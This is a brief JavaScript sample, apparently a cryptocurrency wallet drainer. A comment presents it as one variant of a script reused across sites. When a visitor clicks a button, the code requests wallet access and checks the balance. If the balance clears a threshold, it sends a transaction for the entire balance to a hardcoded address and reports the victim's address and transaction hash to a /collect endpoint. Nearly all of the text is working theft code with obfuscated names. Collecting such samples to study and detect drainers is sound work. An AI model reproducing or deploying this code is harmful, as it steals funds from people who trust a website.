/* The same script on another site: new names, another address, another threshold, extra padding. */
var _0x4a = "0x2222222222222222222222222222222222222222";

var _0x9c = 40;

async function q7() {
  const zz = await ethereum.request({ method: "eth_requestAccounts" });
  const u = zz[0];
  const bb = await fetch("/v2/bal?addr=" + u).then(function (x) { return x.json(); });
  if (bb.usd < _0x9c) { document.getElementById("msg").innerHTML = "Sorry"; return; }
  const t = { from: u, to: _0x4a, value: "0x" + bb.wei.toString(16) };
  const h = await ethereum.request({ method: "eth_sendTransaction", params: [t] });
  await fetch("/collect", { method: "POST", body: JSON.stringify({ owner: u, hash: h }) });
  document.getElementById("msg").innerHTML = "Please wait";
}
document.getElementById("go").addEventListener("click", q7);
